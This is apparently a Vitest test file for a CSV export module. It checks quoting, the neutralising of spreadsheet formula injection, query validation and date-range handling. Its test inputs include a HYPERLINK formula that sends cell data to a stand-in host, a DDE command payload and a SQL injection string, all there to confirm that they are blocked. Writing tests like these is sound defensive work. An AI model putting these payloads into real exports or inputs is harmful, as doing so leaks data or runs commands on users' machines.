import { describe, expect, it } from "vitest";
import { csvCell, exportQuerySchema, neutralizeFormula, resolveExportRange, toCsv } from "@/modules/reporting/exports";

describe("CSV escaping", () => {
  it("leaves plain text, empty and null cells alone", () => {
    expect(csvCell("Studio A")).toBe("Studio A");
    expect(csvCell("")).toBe("");
    expect(csvCell(null)).toBe("");
    expect(csvCell(undefined)).toBe("");
  });

  it("quotes cells with commas, quotes and line breaks, doubling embedded quotes", () => {
    expect(csvCell("a,b")).toBe('"a,b"');
    expect(csvCell('say "hi"')).toBe('"say ""hi"""');
    expect(csvCell("line1\nline2")).toBe('"line1\nline2"');
    expect(csvCell("line1\r\nline2")).toBe('"line1\r\nline2"');
  });

  it("writes numbers, booleans and dates as data, not text", () => {
    expect(csvCell(42)).toBe("42");
    expect(csvCell(-1250)).toBe("-1250"); // a negative number is NOT a formula: it must stay numeric
    expect(csvCell(0.5)).toBe("0.5");
    expect(csvCell(Number.NaN)).toBe("");
    expect(csvCell(Number.POSITIVE_INFINITY)).toBe("");
    expect(csvCell(true)).toBe("true");
    expect(csvCell(false)).toBe("false");
    expect(csvCell(new Date("2026-03-11T16:00:00Z"))).toBe("2026-03-11T16:00:00.000Z");
    expect(csvCell(new Date("not a date"))).toBe("");
  });
});

describe("spreadsheet formula injection", () => {
  it.each(["=SUM(A1:A9)", "+1+1", "-2+3", "@SUM(A1)", "\tcmd", "\rcmd"])("neutralises a cell starting with %j", (s) => {
    const out = neutralizeFormula(s);
    expect(out.startsWith("'")).toBe(true);
    expect(out).toBe(`'${s}`);
  });

  it("neutralises dangerous strings end to end, including the HYPERLINK exfiltration pattern", () => {
    const evil = '=HYPERLINK("http://evil.test/?x="&A1,"click")';
    const cell = csvCell(evil);
    expect(cell).toBe(`"'=HYPERLINK(""http://evil.test/?x=""&A1,""click"")"`);
    expect(cell.startsWith('"\'=')).toBe(true);
  });

  it("applies to a CR-leading cell AFTER deciding it needs quotes", () => {
    expect(csvCell("\r=1+1")).toBe('"\'\r=1+1"');
  });

  it("does not touch strings whose dangerous character is not first, or that merely look numeric", () => {
    expect(neutralizeFormula("a=b")).toBe("a=b");
    expect(neutralizeFormula("Sam-Lee")).toBe("Sam-Lee");
    expect(neutralizeFormula("2026-03-11")).toBe("2026-03-11");
    expect(neutralizeFormula("")).toBe("");
  });

  it("neutralises a hostile first name in a full document and keeps the structure intact", () => {
    const csv = toCsv(["member_id", "first_name"], [["m1", "=cmd|' /C calc'!A0"], ["m2", "Ana"]]);
    const lines = csv.trimEnd().split("\r\n");
    expect(lines).toHaveLength(3);
    expect(lines[1]).toBe("m1,'=cmd|' /C calc'!A0");
    expect(lines[2]).toBe("m2,Ana");
  });

  it("neutralises header cells too", () => {
    expect(toCsv(["=bad", "ok"], []).split("\r\n")[0]).toBe("'=bad,ok");
  });
});

describe("toCsv", () => {
  it("emits CRLF line endings, a header row and a trailing CRLF", () => {
    expect(toCsv(["a", "b"], [[1, "x"], [2, "y,z"]])).toBe('a,b\r\n1,x\r\n2,"y,z"\r\n');
  });
  it("an empty result is still a valid document with just the header", () => {
    expect(toCsv(["a", "b"], [])).toBe("a,b\r\n");
  });
});

describe("export query validation", () => {
  it("accepts a preset range, an explicit date range and an optional studio", () => {
    expect(exportQuerySchema.safeParse({ range: "28" }).success).toBe(true);
    expect(exportQuerySchema.safeParse({ from: "2026-03-01", to: "2026-03-11" }).success).toBe(true);
    expect(exportQuerySchema.safeParse({ studio: "6f1d4e0a-3b3c-4b57-9d6a-0c1f6a0e2b11" }).success).toBe(true);
    expect(exportQuerySchema.safeParse({}).success).toBe(true);
  });
  it("treats empty strings as absent (a blank form field)", () => {
    expect(exportQuerySchema.parse({ range: "", studio: "", from: "", to: "" })).toEqual({});
  });
  it("rejects malformed values and half-given date ranges", () => {
    expect(exportQuerySchema.safeParse({ range: "30" }).success).toBe(false);
    expect(exportQuerySchema.safeParse({ studio: "not-a-uuid" }).success).toBe(false);
    expect(exportQuerySchema.safeParse({ from: "2026-13-40", to: "2026-03-11" }).success).toBe(false);
    expect(exportQuerySchema.safeParse({ from: "2026-03-01" }).success).toBe(false);
    expect(exportQuerySchema.safeParse({ studio: "' or 1=1 --" }).success).toBe(false);
  });
});

describe("export range resolution", () => {
  const now = new Date("2026-03-11T16:00:00Z");
  const tz = "America/Chicago";

  it("defaults to the last 28 days ending now", () => {
    const r = resolveExportRange({}, now, tz);
    if ("error" in r) throw new Error(r.error);
    expect(r.to).toEqual(now);
    expect((r.to.getTime() - r.from.getTime()) / 86_400_000).toBe(28);
  });

  it("explicit dates are inclusive local days: to is the start of the NEXT local day", () => {
    const r = resolveExportRange({ from: "2026-03-01", to: "2026-03-01" }, now, tz);
    if ("error" in r) throw new Error(r.error);
    expect(r.from.toISOString()).toBe("2026-03-01T06:00:00.000Z"); // CST, UTC-6
    expect(r.to.toISOString()).toBe("2026-03-02T06:00:00.000Z");
  });

  it("rejects an inverted or over-long range", () => {
    expect(resolveExportRange({ from: "2026-03-11", to: "2026-03-01" }, now, tz)).toHaveProperty("error");
    expect(resolveExportRange({ from: "2024-01-01", to: "2026-03-01" }, now, tz)).toHaveProperty("error");
  });
});
